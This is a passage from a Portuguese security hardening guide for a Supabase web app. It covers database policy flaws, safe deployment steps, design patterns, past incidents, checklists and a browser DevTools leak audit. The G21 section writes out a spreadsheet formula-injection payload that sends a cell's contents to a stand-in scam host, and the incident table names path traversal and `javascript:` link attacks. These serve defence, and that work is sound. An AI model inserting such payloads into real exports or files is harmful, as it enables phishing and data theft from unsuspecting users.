  antes de fechar a própria linha.

#### G17. Campo sensível que a tela muda por função, mas a tabela aceita direto
- **Em palavras simples:** existe uma função oficial (que grava quem fez e quando), mas a policy de `update` da tabela
  deixa o mesmo campo ser mudado direto; e o histórico pode ser editado e apagado.
- **Exemplo:** quem tem "Editar cliente" tira o amigo da lista de bloqueio direto na tabela e apaga as linhas do
  histórico: nada aparece no cadastro.
- **Como achar:** colunas de bloqueio/situação/aprovação com função `definir_*` própria; histórico com policies de
  `update`/`delete` para a equipe.
- **Como corrigir:** gatilho `before insert or update` que recusa mudar esses campos quando quem chama é a tela
  (`auth.uid()` presente e `current_user` = `authenticated`); a função `security definer` passa. Histórico **só de
  acréscimo**: sem policy de `update/delete` e `revoke` desses comandos.
- **Como confirmar:** prova: o funcionário muda o campo direto (recusado), apaga o histórico (continua lá) e salva o
  resto do cadastro (passa); pela tela, bloquear e desbloquear pela função funciona.
- **Armadilha:** o gatilho precisa deixar passar o servidor e as funções autorizadas, senão a própria função oficial
  quebra.

#### G18. Autor e data vindos da tela (regras de "quem criou" e "janela de N minutos")
- **Em palavras simples:** uma regra libera algo "para quem criou o registro nos últimos 30 minutos", mas `criado_por` e
  `created_at` vêm da tela e podem ser trocados depois.
- **Exemplo:** a Júlia, só com "Adicionar passageiro", troca o autor do passageiro de um colega para ela e cria um com
  data no futuro: a janela fica aberta para sempre e ela lança pagamentos.
- **Como achar:** policies/funções com `created_by = auth.uid()` ou `created_at > now() - interval`.
- **Como corrigir:** gatilho que **fixa** autor e data na criação (`auth.uid()`, `now()`) e **copia os antigos** em
  toda alteração feita pela tela.
- **Como confirmar:** prova alterando autor e data de um registro existente (não mudam) e criando com data futura
  (gravado com agora).
- **Armadilha:** importação e cópia de dados pelo servidor não têm `auth.uid()`: o gatilho deixa passar.

#### G19. Trava que vale para alterar, mas não para criar (ou apagar e recriar)
- **Em palavras simples:** o gatilho protege a coluna no `update`; criar um registro novo (ou apagar e recriar) grava o
  valor que quiser.
- **Exemplo:** sem a caixa de custo, o funcionário não troca o custo do setor, mas cria um setor novo com custo
  R$ 0,00 e os ingressos novos saem com lucro falso.
- **Como achar:** gatilhos `before update` de proteção sem o par `before insert`.
- **Como corrigir:** o mesmo gatilho (ou um irmão) no `insert`: sem a caixa, a coluna nasce vazia (o responsável
  preenche) ou o valor é recusado.
- **Como confirmar:** prova criando com o valor proibido (nasce vazio) e apagando/recriando.
- **Armadilha:** zerar com `0` pode parecer valor válido em relatório; prefira `null` quando a coluna aceita.

#### G20. Limite contra abuso que vira arma (global, por empresa, por CPF)
- **Em palavras simples:** limites contados **por empresa** ou **globais** deixam um só atacante bloquear todo mundo; o
  contador por CPF deixa um estranho trancar o CPF de outra pessoa.
- **Exemplo:** alguém manda 3 mensagens por segundo e esgota o minuto da empresa: o "SAIR" da Dona Rita e o
  comprovante de R$ 100,00 do Carlos ficam sem resposta. 300 pedidos vazios de 16 endereços travam o cadastro público
  por uma hora. Um colega erra o CPF da Ana 25 vezes e ela não compra o upgrade.
- **Como achar:** contadores sem a chave do remetente; limite global contado **antes** de validar o pedido; contador
  por CPF que soma em todas as viagens; sucesso que zera o contador do atacante.
- **Como corrigir:** contador **por remetente** antes do da empresa (pedidos de sair e botões fora da conta da
  empresa); limite global só **depois** de validar (ou nenhum, se a resposta não revela nada); contador por CPF **por
  viagem/jogo** e só somando no diário quando o CPF existe ali; tetos por telefone e por dia para o que gasta IA paga
  (e não ler de novo o mesmo arquivo: hash).
- **Como confirmar:** teste com dois remetentes (um passa do limite, o outro continua); teste de texto do código que
  confere que o limite vem antes da chamada que gasta.
- **Armadilha:** limite em memória não vale entre cópias da função: guarde no banco. Contador fora do ar: libera e loga
  (não derrube o atendimento).

#### G21. Planilha montada à mão (fórmula no nome)
- **Em palavras simples:** o CSV é montado com `"${nome}"`; um nome que começa com `=`, `+`, `-`, `@`, tab ou CR vira
  fórmula ao abrir no Excel.
- **Exemplo:** alguém se cadastra pelo formulário público com `=HYPERLINK("https://golpe/?"&B2;"clique")` no nome; o
  dono exporta a planilha de comissões e clica.
- **Como achar:** `.join(';')`/`.join(',')` com campos de texto do cliente fora da função padrão de CSV do projeto.
- **Como corrigir:** função única de célula (`celulaSegura`): `'` na frente desses começos, aspas e aspas dobradas; um
  teste que falha se uma tela montar o nome entre aspas à mão.
- **Como confirmar:** teste com cada caractere de começo.
- **Armadilha:** existem várias exportações no projeto; procure todas (a do financeiro pode já estar certa e a dos
  módulos antigos não).

#### G22. Link gravado pela equipe que sai em mensagem automática
- **Em palavras simples:** a tela valida o formato (ex.: só convite do WhatsApp), mas o banco aceita qualquer endereço,
  e as mensagens automáticas saem do número oficial com esse link.
- **Exemplo:** o Carlos, com "Editar viagem", troca o link do grupo por um site falso de Pix; a revelação do presente
  sai com o botão "Entrar no grupo" apontando para lá.
- **Como achar:** colunas de link que entram em textos automáticos; comparar a regex da tela com o banco.
- **Como corrigir:** CHECK no banco com a mesma regra da tela (conte antes quem violaria).
- **Como confirmar:** prova gravando um site de fora (recusado) e o convite certo (passa).
- **Armadilha:** a tela costuma limpar `?` e `#` antes de validar; a regex do banco precisa aceitar o mesmo formato
  final.

#### G23. Função de envio que aceita qualquer destino
- **Em palavras simples:** a função de mandar mensagem confere só a caixa da finalidade que o próprio funcionário
  declara; número e texto vêm da tela.
- **Exemplo:** o Pedro, só com "Enviar aniversário", manda "Sua vaga vence hoje, pague no Pix [chave dele]" para um
  número qualquer, pelo número oficial da empresa.
- **Como achar:** funções de envio com `telefone` e `mensagem` livres no corpo, sem busca no cadastro.
- **Como corrigir:** o servidor confere o destino (cliente cadastrado, fora da lista de bloqueio) por uma função que só
  o servidor chama; quem configura a automação continua livre. O ideal completo é o servidor montar o texto dos
  modelos fixos (mudança grande: registre se ficar para depois).
- **Como confirmar:** prova da função de destino (cadastrado = ok, estranho = desconhecido, bloqueado = bloqueado, a
  tela não chama a função) e teste da regra pura.
- **Armadilha:** compare telefone pelo DDD e os 8 últimos dígitos: o cadastro guarda com máscara, com e sem o 9 e com
  e sem o 55.

---

## Parte 5 — Como corrigir sem quebrar: publicação segura

### 5.1 Antes de mudar
1. Mostre ao dono: **como está**, **como fica**, **o que pode afetar**, **como reverter**.
2. Procure **quem usa** o que você vai fechar: `grep` no front e nas funções, policies que chamam a função
   (`select * from pg_policies where qual like '%nome_da_funcao%'`), gatilhos.
3. Decida a **ordem** (5.3).

### 5.2 A migration
- Número **acima da maior existente** (`ls supabase/migrations | tail -3`); se há outra sessão trabalhando, confira de novo antes de aplicar.
- Cabeçalho: **PROBLEMA** (com a evidência), **CORREÇÃO**, **QUEM USA**, **ORDEM DE PUBLICAÇÃO**, **COMO REVERTER** (SQL).
- Termine com um **bloco `DO` de verificação** que falha se a correção não pegou (bucket ainda público, função ainda
  executável, campo sensível ainda na definição). A migration falha e desfaz sozinha (padroes-correcao.sql §6).
- Mudanças que apagam dados: trava que aborta se houver linha inesperada.

### 5.3 Ordem de publicação
- **Regra de fundo:** o código novo não pode chamar o que ainda não existe; o banco novo não pode quebrar o código que está no ar.
- **Padrão:** banco → funções → site.
- **Fechar um caminho antigo:** caminho novo → trocar as telas → publicar o site → fechar o antigo.
- **Grant por coluna:** site (sem `select('*')`) → migration.
- **CORS por lista:** segredos (`ALLOWED_ORIGINS`, `SITE_URL`) → funções.
- **Cron com segredo:** banco (disparador manda o segredo) → funções (passam a exigir).
- **Remover um módulo:** site → apagar funções → banco.

### 5.4 Ensaiar, simular, aplicar
```bash
# ensaio: rode a migration dentro de uma transação desfeita (psql ou SQL Editor)
#   begin; \i supabase/migrations/<versao>_<nome>.sql  -- + testes por perfil
#   rollback;
supabase db push --linked --dry-run      # deve listar SÓ as suas migrations
supabase db push --linked                # aplica
supabase migration list --linked         # confere
```
Se o histórico estiver desalinhado: aplique uma migration por vez (`psql "$DATABASE_URL" -v ON_ERROR_STOP=1 --single-transaction -f arquivo.sql`)
e registre com `supabase migration repair --linked --status applied <versão>`. Nunca `--include-all` sem entender.

### 5.5 Funções do servidor
```bash
deno check --no-lock --no-config supabase/functions/<nome>/index.ts
supabase functions deploy <nome> [<nome2> ...] --project-ref <PROJECT_REF>
supabase functions delete <nome> --project-ref <PROJECT_REF>     # código fica no git
supabase secrets set NOME=valor --project-ref <PROJECT_REF>
supabase secrets unset NOME --project-ref <PROJECT_REF>
```
Republique também as funções que **importam** um arquivo compartilhado alterado.

### 5.6 Site
- Testes + `tsc` com 0 erros numa **cópia limpa** do commit (sem o lixo local nem o trabalho de outras sessões):
  ```bash
  git worktree add --detach /tmp/copia-limpa HEAD
  ln -s "$PWD/node_modules" /tmp/copia-limpa/node_modules
  (cd /tmp/copia-limpa && npx tsc -p tsconfig.app.json --noEmit)
  git worktree remove --force /tmp/copia-limpa
  ```
- Só então `git push` (a Vercel publica sozinha). Não precisa ficar vigiando o deploy; olhe a lista de deploys só se algo "não entrou no ar".

### 5.7 Conferir depois de publicar
- De fora, com tokens falsos: `scripts/conferir-endpoints.mjs` (cada função responde 401/403/404 como esperado).
- No catálogo: `has_function_privilege`, `storage.buckets`, contagem de registros limpos.
- Repita o teste do visitante.

### 5.8 Trocar um segredo exposto
1. Gere o valor novo sem exibir (`openssl rand -hex 32` direto no comando de gravação).
2. Grave em todos os lugares que usam (Vault do banco **e** segredos das funções, com o mesmo valor).
3. Confira por **hash** (o `supabase secrets list` mostra o sha256 do valor; compare com o sha256 do Vault), sem imprimir o valor.
4. Confirme que a rotina que usa o segredo continuou funcionando (ex.: a próxima execução do cron respondeu 200).

### 5.9 Várias sessões/agentes no mesmo repositório
- **Nunca** `git stash`, `git checkout -- .`, `git reset` (apaga o trabalho dos outros).
- Commit **só dos seus arquivos** (`git add <arquivos>` + `git commit --only <arquivos>` ou `--pathspec-from-file`).
- Arquivo mexido por duas sessões: confira o diff linha a linha antes do commit; na dúvida, separe as linhas.
- O `tsc` na cópia limpa pega a mistura (já pegou: duas linhas de outra sessão dependiam de um arquivo ainda não commitado).
- Migrations: número acima da maior existente, `--dry-run` mostrando só as suas.

### 5.10 Comunicar
- O que mudou, em linguagem simples; o que muda para o usuário final; o que **não** foi testado; o que você fez **além do pedido** e como reverter.
- Acrescente os testes manuais ao roteiro de testes do projeto.

---

## Parte 6 — Padrões de desenho aprovados

### 6.1 Página pública sem login
- O link é igual para todos os participantes (ex.: da viagem); a pessoa **prova quem é** (ex.: CPF + cidade de embarque + 4 últimos dígitos do telefone).
- Tudo passa por uma edge function: ela confere a prova, aplica limites (sessão, identidade, IP; curto e longo) e devolve **só o cartão daquela pessoa**.
- Busca por nome nunca abre cartão; erro sempre genérico; ids de terceiros viram temporários.
- Link vence (ex.: 2 dias depois do evento).
- Alternativa quando não há prova natural: token **por pessoa**, 256 bits, revogável, com validade.

### 6.2 Equipe externa (guia, parceiro)
Senha por evento (bcrypt), sessão curta (12 h), versão que invalida sessões ao gerar senha nova, senha mostrada uma vez, bloqueio por IP (não por evento: senão alguém bloqueia de propósito), validade após o evento.

### 6.3 Sessão própria (fora do Supabase Auth)
JWT assinado com segredo próprio (sem valor de reserva); id do usuário **dentro** do token; duração curta; versão para revogar; `ativo` conferido a cada chamada.

### 6.4 Links assinados
HMAC-SHA256 com rótulo de finalidade e versão (`finalidade:v1:id`), chave dedicada por finalidade, 128 bits, comparação em tempo constante. Formato antigo aceito só por prazo definido.

### 6.5 Permissões
- Papéis (desenvolvedor, dono, admin, funcionário) + caixas de permissão por área.
- A **mesma** função de permissão na tela e no banco; mapa tabela → área para gravação.
- "Equipe ativa" é pré-condição de tudo; bloqueio é imediato.
- Funcionário novo nasce com o mínimo; caixa nova herda da antiga no dia da mudança (ninguém perde acesso de surpresa).
- Dado pessoal mascarado (`•••`) para quem não tem a caixa.

### 6.6 Dinheiro
Preço sempre no servidor; total congelado no pedido; webhook com três barreiras; idempotência; pedido pago nunca volta por webhook.

### 6.7 Arquivos
Bucket privado; referência no banco; link temporário gerado no servidor só para o dono do arquivo; lista fechada de buckets; caminho em formato fechado; assinatura com o login de quem pede.

### 6.8 Falha fechada (sempre que possível)
Sem segredo → recusa. Consulta de permissão falhou → "não". Token inválido → bloqueia. Função nova não nasce aberta ao visitante (`alter default privileges ... revoke execute on functions from anon`).

### 6.9 O servidor não precisa de policy
`service_role` passa por cima da RLS. Para dados só do servidor: RLS ligada **sem** policy e grant só para `service_role`.

---

## Parte 7 — Incidentes reais e lições

| O que aconteceu | Lição |
|---|---|
| Policy `using (true)` expôs todos os clientes, com CPF, telefone e e-mail | Rode o teste do visitante em todo projeto, hoje |
| Uma auditoria "OK" testou só o visitante; a função de SQL livre estava aberta para qualquer logado | Teste também como `authenticated` sem permissão |
| Correções aplicadas direto no painel sumiram na cópia do banco | Tudo vira migration |
| Teste "217 tabelas devolvem `[]`" passou uma tabela aberta porque estava vazia | Prove com 42501 ou com a policy |
| Restringir uma função usada numa policy esvaziou a vitrine pública | Procure quem usa antes de fechar |
| Teste de envio automático disparou 17 WhatsApps reais | Nunca teste envio em lote em produção |
| `supabase config push` sobrescreveu o login de vários apps | Nunca use como simulação |
| 4 erros de tipo "antigos" pararam o site por 11 dias | Base zero; `tsc` em cópia limpa |
| Segredo interno legível por qualquer logado permitia baixar o banco | Revise grants de funções `SECURITY DEFINER`; troque o segredo |
| Path traversal com `%2e%2e` assinaria o backup do banco | Revisão independente antes de publicar; assinar com o login de quem pede |
| Link de comprovante virou chave-mestra da base de clientes | Link identifica, não autoriza |
| `javascript:` gravado num comprovante roubaria a sessão do dono | `hrefSeguro`/`linkSeguroParaPrevia` + CHECK no banco |
| Chave de serviço de outro projeto ficou num dump antigo no git | Procure no histórico; troque a chave |
| Commit levou linhas de outra sessão que dependiam de arquivo não commitado | `tsc` em cópia limpa antes do push |
| `deno check` revelou aviso ao operador que nunca era enviado | Rode `deno check` nas funções |
| Scripts do repositório gravavam no projeto de produção com o ref fixo | Scripts leem o `.env` e recusam produção |
| Link de assinatura legível por todo funcionário (com o CPF que ele também vê, dava para assinar pelo cliente) | Credencial portadora: permissão por coluna + função que entrega e registra quem pegou (G1) |
| O link também ficava inteiro na fila de envio em massa | Fila com marcador; o servidor troca na hora de enviar (G2). Achado só na revisão independente |
| Chave do WhatsApp e endereço do servidor dentro de uma coluna de configuração editável | Segredo em coluna própria, permissão por coluna, tela lê uma visão resumida (G3) |
| Crédito da desistência chamado sozinho: o passageiro ganhava o crédito e continuava na viagem | Operação de dinheiro numa função só, tudo ou nada; `revoke ... from public` (G6) |
| Transferência aceitava passeio a R$ 0,00 e virava R$ 450,00 de crédito | O servidor lê o preço no destino e limita a saída à sobra real (G7) |
| Trava nova (proibir a forma "crédito") quebrou o botão "Usar crédito" do próprio sistema | Marca da transação em volta da chamada interna; prova do caminho legítimo (G8) |
| Distrato nascia pendente e ia para a fila de WhatsApp antes de a desistência ser confirmada | Situação "rascunho", liberada na mesma transação (G12) |

---

## Parte 8 — Checklist final

Copie e marque.

**Banco**
- [ ] Toda tabela com RLS
- [ ] Nenhuma policy `anon`/`public` com `true` ou `IS NOT NULL` em dado sensível
- [ ] Nenhuma policy "só tem login" em tabela de equipe (usa equipe ativa + permissão)
- [ ] `anon` sem `INSERT/UPDATE/DELETE/TRUNCATE` (exceto grants mínimos documentados)
- [ ] Privilégios padrão ajustados (tabela e função nova não nascem abertas)
- [ ] Nenhuma função `SECURITY DEFINER` sensível executável por `anon`/`authenticated` sem trava interna
- [ ] Todas as `SECURITY DEFINER` com `search_path` fixo
- [ ] Views com `security_invoker`
- [ ] Bloqueio imediato (`ativo` em toda checagem; sessões encerradas)
- [ ] Nenhuma tabela de backup parada em produção
- [ ] `supabase db advisors --type security` revisado

**Storage**
- [ ] Buckets com dado pessoal privados; links temporários
- [ ] Visitante não lista nem grava (exceto upload rígido documentado)
- [ ] Assinatura de arquivo com lista fechada de buckets e caminho em formato fechado

**Edge functions**
- [ ] Toda função checa quem chama antes de ler dados (`verify_jwt` não basta)
- [ ] Nada de "interno" decidido pelo corpo; cron com segredo
- [ ] Hierarquia por alvo em funções de usuário
- [ ] Segredos sem valor de reserva
- [ ] CORS por lista; `SITE_URL` do servidor
- [ ] IP pelo último item / `cf-connecting-ip`; limites que falham fechado no login
- [ ] Webhooks: assinatura obrigatória + reconsulta + valor + idempotência
- [ ] Erros genéricos; log sem dado pessoal
- [ ] `deno check` sem erros

**Rodada de 18/12/2026**
- [ ] Nenhuma coluna de credencial (código de link, chave de API, senha de webhook) legível por `authenticated` sem necessidade
- [ ] Segredo em coluna jsonb de configuração: permissão por coluna e visão resumida para as telas
- [ ] Link/código nunca gravado inteiro em fila, histórico ou log que a equipe lê (marcador + troca no servidor)
- [ ] Operação de dinheiro = uma função só, tudo ou nada; pedaços só do servidor (`has_function_privilege` = false para `authenticated`)
- [ ] Servidor confere preço e valores vindos da tela com o catálogo
- [ ] Toda trava nova tem prova do ataque **e** do caminho legítimo
- [ ] Documento que dispara envio nasce "rascunho" até a operação confirmar
- [ ] Teste de migrações que barra coluna nova sem `grant` e `grant` da tabela inteira
- [ ] Prova SQL que falhou antes e passou depois, arquivada; produção conferida por leitura de volta

**Páginas públicas**
- [ ] Token forte, individual ou com prova de identidade
- [ ] Validade e revogação
- [ ] Limites curto e longo; respostas iguais
- [ ] API entrega só o que a tela mostra
- [ ] `noindex`; token fora de logs; `Referrer-Policy`

**Front**
- [ ] Sem `service_role` no bundle
- [ ] XSS: escape, lista de permitidos, iframe sandbox
- [ ] `href`/`src` com valor do banco passam por `hrefSeguro`/`linkSeguroParaPrevia`
- [ ] Link aberto pela própria origem (aba, `blob:`, `<iframe>`) só `https`/pasta privada; cópia local sempre PDF (G14)
- [ ] Cada pasta de arquivos com as caixas da tabela irmã, não "a área inteira" (G15)
- [ ] Ninguém altera a própria linha de permissões; linha de dono só o desenvolvedor (G16)
- [ ] Limites por remetente/CPF por viagem; global só depois de validar; o que gasta IA tem teto diário (G20)
- [ ] CSV com célula protegida contra fórmula (G21); envio de mensagem confere o destino no servidor (G23)
- [ ] Headers de segurança; CSP sem `unsafe-inline` (quando possível)
- [ ] `npm audit` de produção limpo
- [ ] Sem páginas de desenvolvedor esquecidas

**Processo**
- [ ] Segredos fora do git; histórico verificado; chaves expostas trocadas
- [ ] Cadastro aberto do Auth desligado (se não for usado)
- [ ] Proteção de senha vazada e MFA para quem administra
- [ ] Tudo em migration; histórico alinhado
- [ ] `tsc` 0 erros; testes passando
- [ ] Roteiro de testes manuais atualizado
- [ ] Varredura independente feita (Claude Security ou equivalente)

---

## Parte 9 — Vazamento pelo navegador: abas Rede, Console e Aplicação (F12)

### Por que isto importa

**Tudo o que chega ao navegador é público para quem está usando a página.** Não importa se a tela mostra ou
esconde: se o servidor mandou, qualquer pessoa vê apertando F12. "A tela não mostra" **não é proteção**.

Foi assim que confirmamos (e depois provamos o fechamento de) alguns dos vazamentos mais graves: a página
mostrava só o cartão da pessoa, mas a **resposta** que chegava ao navegador trazia a lista inteira do ônibus, com
CPF, telefone e data de nascimento de todo mundo.

Este é o teste mais simples e mais revelador do guia. **Qualquer pessoa consegue fazer, sem ser técnica.**

### 9.1 Passo a passo: aba Rede (Network)

1. Abra o Chrome numa **janela anônima** (Ctrl+Shift+N / Cmd+Shift+N), para não usar o seu login de dono.
2. Abra a página que quer testar (ex.: o link que um cliente recebe).
3. Aperte **F12** (Mac: Cmd+Option+I) e clique na aba **Rede** (Network).
4. Marque o filtro **Fetch/XHR** (mostra só as conversas com o servidor) e **recarregue a página** (F5).
5. Use a página normalmente: digite os dados, clique nos botões. Cada ação aparece como uma linha nova.
6. Clique em cada linha e abra a aba **Resposta** (Response) ou **Visualização** (Preview). É ali que está **tudo o que o servidor entregou**.
7. Aperte **Ctrl+F** (Cmd+F) **dentro do painel de Rede** e procure por: `cpf`, `telefone`, `email`, `@`, `nascimento`,
   `endereco`, `token`, `senha`, `hash`, `valor`, `custo`, `selfie`, `ip`. A busca passa por todas as respostas de uma vez.

**O que procurar e por que é grave:**

| Você vê na resposta | Problema |
|---|---|
| Dados de **outras pessoas** (outra linha, outro nome) | vazamento direto: qualquer um com o link vê todos |
| CPF, telefone, e-mail ou nascimento **completos** que a tela não mostra | a API entrega mais do que a tela precisa |
| Uma **lista inteira** filtrada no navegador (a busca acontece "na tela") | o filtro tem que ser no servidor; quem lê a resposta vê todos |
| Valores internos (custo, margem, comissão, dívida de outros) | vazamento de negócio |
| `id`s internos de outras pessoas | podem virar chave para outras rotas (IDOR) |
| Tokens, links assinados, `access_token`, caminhos de arquivos privados | dá para reutilizar e abrir o que não devia |
| O **conteúdo** de um documento antes da pessoa provar quem é | a prova de identidade vira enfeite |
| Mensagem de erro com detalhe interno (`relation ... does not exist`, stack trace) | mapa do sistema para o atacante |

**Confira também os cabeçalhos (aba Cabeçalhos/Headers da linha):**
- `Access-Control-Allow-Origin: *` numa resposta com dado pessoal: qualquer site pode ler.
- Requisições para **outros domínios** (analytics, pixel, chat, fontes). Se a URL da página tem token, ele pode ir junto no `Referer`. A defesa é `Referrer-Policy: strict-origin-when-cross-origin` e não ter rastreadores em páginas com token.

### 9.2 Aba Console

O Console mostra mensagens que o próprio site escreve (`console.log`) e os erros.
- **Dado sensível impresso:** código de ingresso, token, objeto inteiro do cliente, resposta da API. Tudo que está ali, qualquer um lê. Caso real: o código do ingresso aparecia no console.
- **Erros com detalhe interno:** nome de tabela, consulta SQL, caminho de arquivo, chave de variável de ambiente.
- **Avisos de CSP** (`Refused to load...`): mostram o que a política de segurança está bloqueando (bom sinal) ou o que ela deixa passar.

**Correção:** nenhum `console.log` com dado de usuário ou segredo em produção (remova ou use um logger que só
roda em desenvolvimento); erros genéricos para o usuário e detalhe só no log do **servidor**.

### 9.3 Aba Aplicação (Application)

- **Local Storage / Session Storage:** o Supabase guarda ali a sessão de login (`sb-<projeto>-auth-token`). Isso é
  normal, mas explica por que **XSS é tão grave**: um script injetado lê esse valor e leva o login da pessoa (Parte 4, D1 e D3).
  Não guarde ali nada além do necessário (nunca dados de clientes "em cache" de outras pessoas).
- **Cookies:** sessões em cookie precisam de `HttpOnly`, `Secure` e `SameSite`.

### 9.4 Aba Fontes (Sources): o código do site

O JavaScript do site é **público**. Qualquer pessoa baixa e lê.
- Procure (Ctrl+Shift+F, busca em todos os arquivos): `service_role`, `sk_live`, `secret`, `apikey`, `token`, `password`,
  URLs de APIs internas. Caso real: a chave de um servidor de WhatsApp estava no código de uma tela "só para
  desenvolvedor". Esconder a rota no menu não esconde o código.
- **Rotas escondidas** (`/dev-mode`, `/admin-teste`): existem no código, então existem para qualquer um. Caso real: uma
  página permitia trocar a URL e a chave do banco usadas pelo site.
- **Source maps** (`.map`): se publicados, entregam o código-fonte original com comentários. No Vite, `build.sourcemap`
  vem desligado; confira se ninguém ligou para produção.
- A chave **pública** (`anon`) do Supabase aparecer no código é normal; a de serviço, nunca.

### 9.5 A barra de endereço (URL)

Token na URL (`?token=...`) vai para: histórico do navegador, prints, mensagens encaminhadas, logs de servidores e
do próprio sistema (caso real: o diagnóstico de login gravava a URL inteira numa tabela) e, sem `Referrer-Policy`,
para sites de terceiros. Por isso o token **sozinho** não pode ser a única barreira (Parte 6.1): link de cliente vence,
pede prova de identidade e não abre dados de outras pessoas.

### 9.6 Casos reais que encontramos assim

| # | O que aparecia no navegador | Como corrigimos |
|---|---|---|
| 1 | A página "minha viagem" baixava a **lista inteira** de passageiros do ônibus (CPF, telefone, nascimento, valores) e filtrava no navegador; digitar uma letra na busca abria o cartão de outra pessoa | Edge function que confere a identidade e devolve **só o cartão da pessoa**; dados de terceiros reduzidos a nome e foto; ids temporários |
| 2 | A função do link de contrato entregava o **contrato inteiro** (com CPF, assinatura, selfie, IP) antes da pergunta de CPF, mesmo vencido | Resposta pública só com metadados; conteúdo depois do CPF certo e só enquanto válido |
| 3 | O **preço de custo** do revendedor chegava ao navegador do cliente final (revelava a margem) | O servidor manda só o valor que aquela pessoa paga |
| 4 | Um link de operador permitia buscar **qualquer cliente**, com telefone e quanto devia | Ação de operador exige login de equipe com permissão |
| 5 | O **código do ingresso** aparecia no Console | Removido do `console` |
| 6 | A URL com `?token=` era gravada numa tabela de log | Log grava só `origem + caminho`; registros antigos limpos |
| 7 | Chave de API de terceiro no código de uma tela "só desenvolvedor" | Código removido; chave trocada |
| 8 | Erros com `e.message` cru (detalhe interno do banco) | Erro genérico; detalhe só no log do servidor |
| 9 | Coluna de **custo interno** numa view lida pela página pública | Coluna fora da resposta pública (lista explícita de colunas) |
| 10 | Caminho de arquivo privado (selfie) e IP completo do signatário na resposta pública | Fora da resposta; arquivo só por link temporário depois da prova |

### 9.7 Como corrigir (padrão geral)

1. **O servidor decide o que cada um recebe.** A resposta tem só o que **aquela tela, para aquela pessoa**, precisa
   mostrar. Nunca "mande tudo e a tela filtra".
2. **Filtro e busca no servidor.** O navegador nunca recebe a lista para procurar nela.
3. **Lista explícita de colunas** em toda consulta de página pública (nada de `select('*')`), de preferência imposta no banco (grant por coluna, Parte 4 A7).
4. **Mascarar** o que a tela mostra parcialmente (`***.456.789-**`), mascarado **no servidor**.
5. **Ids temporários** para terceiros; nunca o id real de outra pessoa.
6. **Erros genéricos** e iguais para "não existe" e "errado" (anti-enumeração).
7. **Nada de dado no `console`**, nada de segredo no código do site, nada de token em log.
8. **`Referrer-Policy`**, **`noindex`** e **nenhum rastreador** em páginas com token.

### 9.8 Automatizar (opcional)

- **Com o MCP `rea`** (skill `reverse-engineer-anything`): ele abre a página num navegador controlado, com **token falso**,
  e captura o tráfego e os cabeçalhos. Bom para conferir várias páginas de uma vez.
- **Sem IA:** o teste manual acima, com um checklist por página (abaixo). Leva 5 minutos por página.
- Repita o teste **depois de cada correção** e guarde um print da resposta "antes × depois" no relatório.

### 9.9 Checklist por página

- [ ] Abri em janela anônima, com F12 → Rede → Fetch/XHR
- [ ] A resposta tem **só** os dados da pessoa (nada de outras pessoas)
- [ ] Nenhum campo que a tela não mostra (CPF completo, nascimento, custo, ids internos)
- [ ] Nada de token, caminho privado ou link assinado de outra pessoa
- [ ] Errar os dados dá a mesma mensagem que um link inexistente
- [ ] Console sem dados nem erros internos
- [ ] Nenhuma requisição para terceiros levando a URL com token
- [ ] Cabeçalhos: sem `Access-Control-Allow-Origin: *`; `X-Robots-Tag: noindex` nas páginas com link

---

## Parte 10 — Método de trabalho: da varredura à prova (rodada de 18/12/2026)

Como conduzimos uma rodada inteira (73 achados, 7 lotes de correção, várias conversas de IA trabalhando juntas) sem
quebrar o sistema. O método vale para qualquer projeto.

### 10.1 O caminho, em ordem

1. **Varredura independente.** Um scanner (ex.: o plugin Claude Security, que passa cada achado por verificadores
   separados) lê o código inteiro e devolve uma lista bruta, geralmente em inglês.
2. **Fichas em português, com exemplo.** Cada achado vira uma ficha curta: o que é, **um exemplo com pessoa e valor**
   (a Ana, a Marta, R$ 300,00), quem consegue explorar (que caixa/permissão), onde está e a correção proposta. Sem
   termo técnico solto: se aparecer "RLS" ou "definer", explique na mesma frase.
3. **Triagem com o dono.** Três pilhas: **corrigir agora**, **risco aceito** (registrar com as palavras dele e a
   data, ex.: "vamos deixar com o risco conhecido, não acredito que alguém vá fazer isso") e **deixar de fora** (o
   dono agindo contra si mesmo, achado que só trava uma página por uma hora). Quem não decide não corrige.
4. **Lotes.** Agrupe por tema (backup, WhatsApp, crédito, vazamentos de leitura, links de assinatura...). Um lote =
   uma migração + o código que depende dela + uma prova. Achados que pedem **redesenho** (dinheiro em vários passos)
   ganham plano próprio, com decisões numeradas (D1, D2...) e exemplos de conta, antes de qualquer código.
5. **Prova SQL que FALHA antes e PASSA depois** (10.2).
6. **Conta estragada de propósito** (10.3), quando há dinheiro.
7. **Revisão independente** por um agente **separado**, que não leu a conversa: ele recebe o commit e tenta derrubar
   a correção. Na rodada, essa revisão achou 4 problemas reais no primeiro lote e mais um em cada lote seguinte
   (inclusive o link guardado inteiro na fila, G2, e o botão que parou de funcionar, G8).
8. **Teste** (unitário e pela tela, no ambiente de teste, nunca em produção com dado real).
9. **Produção com leitura de volta.** A prova SQL **não roda em produção** (precisa de dados e cria usuários de
   mentira). Em produção: aplicar a migração com `--dry-run` antes, e depois **ler** o resultado: `has_column_privilege`,
   `has_function_privilege`, a função existe, a política mudou, a coluna não é legível. Isso fica registrado.
10. **Documentação** na mesma tarefa: o que mudou, o exemplo, a prova, como reverter e o que **não** foi testado.

### 10.2 A prova que falha antes e passa depois

Um arquivo SQL por migração, com **dois modos** (`scripts/montar_prova.py`):

- **`viva`**: só as conferências, no banco **como está**. Rodada **antes** de aplicar a migração, **tem de dar
  `PROVA_FALHOU`**, listando o que falhou. Se der OK, a prova não pega o problema: reescreva.
- **`nova`**: roda a migração **dentro do bloco** e depois as conferências. Tem de dar **`PROVA_OK`**.

Regras do arquivo (modelo: `scripts/modelo-prova.sql`):
- **Usuários de mentira** (`auth.users` + tabela de permissões) com id fixo e e-mail `.local`; um por perfil
  (só a caixa errada, a caixa certa, administrador).
- Para agir como o usuário: `set_config('request.jwt.claims', ..., true)` + `set local role authenticated`; **sempre
  `reset role` depois**, inclusive no tratamento de erro.
- **Cada conferência soma a um total** e, se falhar, acrescenta uma linha de texto legível ("o Pedro lê o código do
  link"); no fim, **uma exceção** `PROVA_FALHOU (de N conferências): ...` ou `PROVA_OK: N conferências passaram; tudo
  desfeito.`. Como termina em exceção, **tudo é desfeito** (nada fica gravado, nem os usuários de mentira).
- **Os dois lados:** cada prova de bloqueio tem a prova do **caminho legítimo** (G8).
- Erro esperado: capture `insufficient_privilege` (42501), `check_violation` e `raise_exception`; erro **inesperado**
  vira falha com a mensagem.
- O mesmo arquivo que prova a correção deve ser **rodado de novo** depois das migrações seguintes: uma correção nova
